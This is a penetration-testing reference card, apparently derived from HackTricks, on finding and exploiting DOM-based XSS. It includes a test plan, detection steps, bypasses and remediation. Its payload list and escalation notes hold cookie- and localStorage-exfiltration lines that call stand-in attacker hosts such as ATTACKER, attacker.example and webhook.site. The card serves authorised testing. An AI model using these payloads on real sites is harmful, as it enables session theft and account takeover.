# DOM XSS — Sources, Sinks, Gadgets and Interaction-Aware Hunting

`pentesting-web/xss-cross-site-scripting/dom-xss.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/dom-xss.md)

> Attacker-controlled DOM sources (location, cookie, referrer, window.name, web messages, storage) flow unsanitized into dangerous DOM sinks, yielding client-side code execution, open redirect, request/link manipulation, or stored DOM XSS in privileged views.

## Fire when you see (fingerprints)
- JS reads from document.URL / document.documentURI / document.baseURI / location / location.search / location.hash / document.cookie / document.referrer / window.name / history.state / localStorage / sessionStorage / IndexedDB
- JS writes to innerHTML / outerHTML / insertAdjacentHTML / document.write(ln) / eval() / Function() / setTimeout/setInterval with string arg / scriptElement.src/text / element.setAttribute / location(.href/.assign/.replace) / someDOMElement.href|src|action
- jQuery sinks: $.globalEval, $.parseHTML, .html(), .append/.after/.before, jQuery.ajax/$.ajax
- postMessage() send + message event listener that consumes event.data unsafely
- WebSocket constructor fed controllable URL; XMLHttpRequest.open/setRequestHeader with controllable data
- DOM gadget pattern: querySelector('[data-loader]')/getElementById/getElementsByName then uses element's attribute/dataset/text as config fed to a sink
- Frontend interpolates an un-sanitized field into a template literal assigned to innerHTML while sanitizing only some sibling fields (partial DOMPurify)
- Flask app with SESSION_COOKIE_HTTPONLY=False (cookie readable from JS)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* grep bundles/source maps for the source list (`document.URL`/`documentURI`/`baseURI`, `location.search`/`.hash`, `document.cookie`/`.referrer`, `window.name`, `history.state`, `localStorage`/`sessionStorage`/IndexedDB) and the sink list (`innerHTML`/`outerHTML`/`insertAdjacentHTML`/`document.write(ln)`, `eval`/`Function`/`setTimeout`/`setInterval`(string), `script.src`/`.text`, `setAttribute`, `location(.href/.assign/.replace)`, `.href`/`.src`/`.action`, jQuery `.html()`/`$.parseHTML`/`$.globalEval`) and trace one source into one sink · *expect:* at least one traceable source→sink flow · *→* pass: P1 · fail: no flow, class not present here, stop.
- [P0.2] establish controlled attacker+victim accounts; proxy on; run sink hooks / Burp DOM Invader / domloggerpp; baseline the candidate flow and preserve the exact state+action sequence that reaches the sink.

**P1 · Surface mapping**
- [P1.1] URL-driven flows: `location.search`/`.hash`/path/`document.URL` read into a sink (router helpers, `URLSearchParams.get`).
- [P1.2] cross-context sources: `document.cookie`/`.referrer`, `window.name`, `history.state` read into a sink (note implicit global `name` → `window.name`).
- [P1.3] web-message flows: a `postMessage` sender + a `message` listener consuming `event.data` without origin/type checks.
- [P1.4] DOM-gadget + stored/privileged: `querySelector('[data-*]')`/`getElementById`/`getElementsByName` feeding an attribute/dataset/text to a sink; and a server field or storage value rendered via unsanitized `innerHTML` in a privileged (admin list) view — flag partial-DOMPurify fields.

**P2 · Detection probes**
- [P2.1] *do:* seed a distinct canary into `location.search`, `location.hash`, path segments, `document.referrer`, `window.name`, web messages, and storage — vary parameter NAMES as well as values · *expect:* the canary is observed reaching a sink in domloggerpp/DOM Invader · *→* pass: P3 · fail: next source.
- [P2.2] *do:* exercise interaction events (click/type/paste/focus/blur/submit/scroll/resize/drag-drop/history-nav) with hooks running; repeat after async/lazy routes render · *expect:* the canary reaches a sink only on a specific interaction (interaction-gated flow — ~15% more than passive load) · *→* pass: P3.
- [P2.3] *do:* for a DOM gadget inject a node matching the exact selector and inspect the LIVE DOM; for postMessage send crafted `event.data` from an attacker frame · *expect:* `querySelector` returns the attacker node at gadget-run time, or the listener writes `event.data` into a sink without an origin/type check · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* re-run the exact state+action sequence with a REAL payload (not the canary) — baseline vs the one changed source value · *expect:* the parser context is executable — benign `alert(document.domain)` / DOM marker fires — proving the canary flow is a live sink, not mere reflection · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* JS-injection sink — feed `eval`/`Function`/`setTimeout`(string)/`range.createContextualFragment` a benign expression · *expect:* code executes directly (`alert(document.domain)`) · *→* pass: P5. Floor: benign marker only.
- [P4.2] *do:* HTML sink (`innerHTML`/`document.write`) — inject `<img src=x onerror=>` / `<iframe>` (innerHTML rejects `<script>`/svg onload on modern browsers, see Bypasses) · *expect:* the handler fires · *→* pass: P5.
- [P4.3] *do:* DOM-gadget hijack — inject attacker markup parsed BEFORE the legit config node (`<div data-loader=...>`, see Payloads); if a legit selector match wins, try an earlier injection point, duplicate `<body>`/`<html>` start tags, table foster-parenting, or `<frameset>` (see Bypasses) · *expect:* trusted JS reads attacker config into `script.src`/request/navigation · *→* pass: P5.
- [P4.4] *do:* `window.name` abuse — pre-seed a named context (`iframe name=...` / `window.open(url,'<svg/onload=...>')`, see Payloads) so victim code's `innerHTML = name` runs it; or open-redirect/`javascript:` — control the start of a URL written to `location`/`href` · *expect:* `window.name` payload executes, or `javascript:alert(1)` navigates · *→* pass: P5.

**P5 · Escalation & chaining**
- [P5.1] stored DOM XSS in an admin/privileged list view → steal the admin session cookie (works even with a rotating signing secret when `SESSION_COOKIE_HTTPONLY=False`, since this is theft not forgery); or `window.name`/same-origin DOM XSS → read+exfil a `localStorage`/cookie secret (e.g. a Playwright admin flow that pre-seeds secrets then visits user URLs). Use a benign OAST marker (see Payloads); stop at proof in the privileged context.
- [P5.2] HTML-only injection → upgrade to DOM XSS by supplying the element an existing trusted gadget consumes (Related: dom-clobbering); open-redirect start-of-URL control → `javascript:` scheme. Trusted Types is bypassable when report-only, with a permissive default policy, or via pass-through policies. Pivot: csp-bypass.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: the exact state+action sequence, the source value (baseline canary vs real payload), the domloggerpp/DOM Invader source→sink trace, before/after DOM, raw req/resp for any stored field, and a screenshot/HAR of the benign `alert(document.domain)`/DOM marker (or the OAST hit for the exfil chain). Re-confirm with the real payload — a canary flow is not proof. Run the 8-gate. Severity = demonstrated ceiling — reflected DOM XSS < stored-in-admin < secret exfil — not imagined.

**P7 · Write-back**
- record confirmed / refuted (sink sanitized, Trusted Types enforced, or not reachable cross-user) / blocked-by-control + evidence path to this card's `## Live results` and engagement memory; note the exact source→sink pair and the gating interaction so the next session reruns it directly. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context headless browser re-runs the EXACT state+action sequence with a REAL payload (not the canary) — baseline vs the one changed source value — and observes a benign DOM marker EXECUTE in the live document (`window.__x=1` / `console.log`), proving the parser context is executable; a domloggerpp / DOM Invader source→sink trace corroborates the flow. The canary merely reaching the sink is a lead, never the verdict ("a canary flow is not proof"); bytes appearing in HTML is not the signal.
- **Success shapes:** per-sink/context — JS-injection sinks (`eval`/`Function`/`setTimeout`|`setInterval`(string)/`range.createContextualFragment`) run the expression directly; HTML sinks (`innerHTML`/`outerHTML`/`insertAdjacentHTML`/`document.write`) fire via `<img src=x onerror=>`/`<iframe>` (modern browsers reject `<script>`/svg-onload in `innerHTML`); URL/`href`/`location` sinks execute `javascript:` on start-of-URL control (open-redirect → `javascript:`); DOM-gadget (`querySelector('[data-*]')`/`getElementById`/`getElementsByName`) reads an attacker node parsed before the legit config into `script.src`/request/navigation (verified in the LIVE DOM at gadget-run time, with root-tag merge / table foster-parenting / `<frameset>` reordering when a legit match wins); `window.name` persisting a payload that runs on `innerHTML = name`; a stored field rendered via unsanitized `innerHTML` in a privileged (admin-list) view firing in that viewer's context. A marker failing in one context is not a negative for the others.
- **Benign proof (floor):** DOM marker only (`window.__x`/`console.log`), never `alert/confirm/prompt` (freezes automation); operator-controlled victim context; one marker; for the exfil chain a benign OAST token to the operator collector (never a real cookie / `localStorage` secret); stop at the marker — no real session theft.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: reflected DOM XSS requiring victim interaction = Medium; stored DOM XSS executing in another controlled user's/admin context = High; same-origin secret exfil or a session-scoped action / ATO actually landed = Critical. The interaction requirement and the `SESSION_COOKIE_HTTPONLY=False` theft-not-forgery precondition are recorded separately, never folded into the band.
- **Fallback:** clean deterministic oracle (real-payload replay → live-DOM marker execution + domloggerpp / DOM Invader source→sink trace).

**Dedup:** per-input · key = the source→sink pair (the controllable source × the sink region) + the gating interaction, per reflection/storage point — host + route-template + the param/field — each its own `textContent`/scheme-validation/Trusted-Types fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Grep bundles/source maps for the sink list and for URLSearchParams.has/get, location.search/hash, router helpers, switch statements, regex/string comparisons that gate the vulnerable branch
- Seed a distinct canary into location.search, location.hash, path segments, document.referrer, window.name, web messages, and storage — vary parameter NAMES as well as values
- Keep sink hooks / DOM Invader / domloggerpp running while exercising clicks, typing, paste, focus/blur, form submit, scroll, resize, drag/drop, history navigation; repeat after async/lazy-loaded routes render
- Interaction fuzzing finds ~15% more flows than passive load; DSE (SWIPE) synthesizes URL params/fragments that reach branches ordinary wordlists miss
- For a DOM gadget: inject a node matching the exact selector, inspect the LIVE DOM (not response source), and check which node querySelector returns at the moment the gadget runs
- Preserve the exact state+action sequence reaching the sink; re-test with the real payload because a canary flow is not proof the parser context is executable


## Exploitation
- JavaScript injection sinks execute code directly: eval(), Function() constructor, setTimeout/setInterval/setImmediate(string), execCommand/execScript, range.createContextualFragment()
- Markup injection to HTML sinks (innerHTML/outerHTML/insertAdjacentHTML/document.write): innerHTML rejects <script> and svg onload on modern browsers, so use <img>/<iframe> with onerror/onload handlers
- DOM gadget hijack: inject attacker markup (e.g. <div data-loader="https://attacker/payload.js">) parsed BEFORE the legit config node so trusted JS reads attacker config into script.src / request / navigation sink
- window.name abuse: pre-seed a named browsing context with HTML/JS (iframe name=... or window.open(url, '<svg/onload=...>')); window.name persists across cross-origin navigation and executes if victim code does element.innerHTML = name
- Stored DOM XSS: persist payload in a server-side field (e.g. bug report 'details') that an admin list renders via unsanitized innerHTML — fires in the privileged viewer's context
- Open redirect / javascript: navigation: controlling the start of a URL written to location/href allows javascript:alert(1) style execution
- Admin/automation (Playwright) flows that pre-seed secrets in localStorage/cookies then visit user URLs: any DOM XSS or javascript: URL in that flow exfiltrates the seeded secret


## Escalation
- Benign DOM marker → attribute injection → JS execution in another user's/admin context (stop at benign alert()/DOM-marker proof)
- Open redirect start-of-URL control → javascript: scheme execution
- Stored DOM XSS in admin list view → steal admin session cookie (works even with rotating signing secret when SESSION_COOKIE_HTTPONLY=False, since theft not forgery is used)
- HTML-only injection that looked harmless → DOM XSS by supplying the element an existing trusted gadget consumes
- window.name DOM XSS → same-origin storage/localStorage read and exfiltration


## Bypasses
- innerHTML won't run <script> or svg onload on modern browsers → switch to <img src=x onerror=> or <iframe>
- Legitimate selector match wins over injected node → try earlier injection point, duplicate <body>/<html> start tags to merge attacker attributes into the root element, table foster-parenting of an invalid child (e.g. <div> before a <table>), or <frameset> replacing an implicitly-created body
- Duplicate IDs/names to influence selector order and collection indexing
- Trusted Types may be bypassable when deployed report-only, with a permissive default policy, or via pass-through policies


## Payloads
```
<iframe name="<img src=x onerror=fetch('https://oast/?f='+btoa(localStorage.flag))>" src="https://target/page"></iframe>
window.open('https://target/page', "<svg/onload=alert(document.domain)>")
<div data-loader="https://attacker.example/payload.js"></div>
<img src=x onerror=fetch('http://ATTACKER/?c='+document.cookie)>
javascript:fetch('https://webhook.site/<id>?flag='+encodeURIComponent(localStorage.getItem('flag')))
```


## Tools
- domloggerpp (browser extension to watch data reaching sinks)
- eslint-plugin-no-unsanitized
- Burp DOM Invader
- SWIPE artifact (taint-enabled Chromium, UI fuzzing + dynamic symbolic execution) — Docker workflow in page
- domxsswiki (wisec) updated sources/sinks list


## Notes
- Hardest XSS class to find — must read JS and trace a controllable object into an abusable sink
- Remediation pairing for reports: textContent over innerHTML; validate scheme+origin before location/href; CSP + Trusted Types to reject string assignments to HTML/script sinks
- Implicit global: referencing `name` without var/let/const resolves to window.name
- Research-backed: NDSS 2026 interaction fuzzing + URL synthesis; CCS 2025 'In the DOM We Trust' gadget reading


## Related
- dom-clobbering.md
- content-security-policy-csp-bypass (Trusted Types require-trusted-types-for)
- debugging-client-side-js.md
- xss-cross-site-scripting/README.md
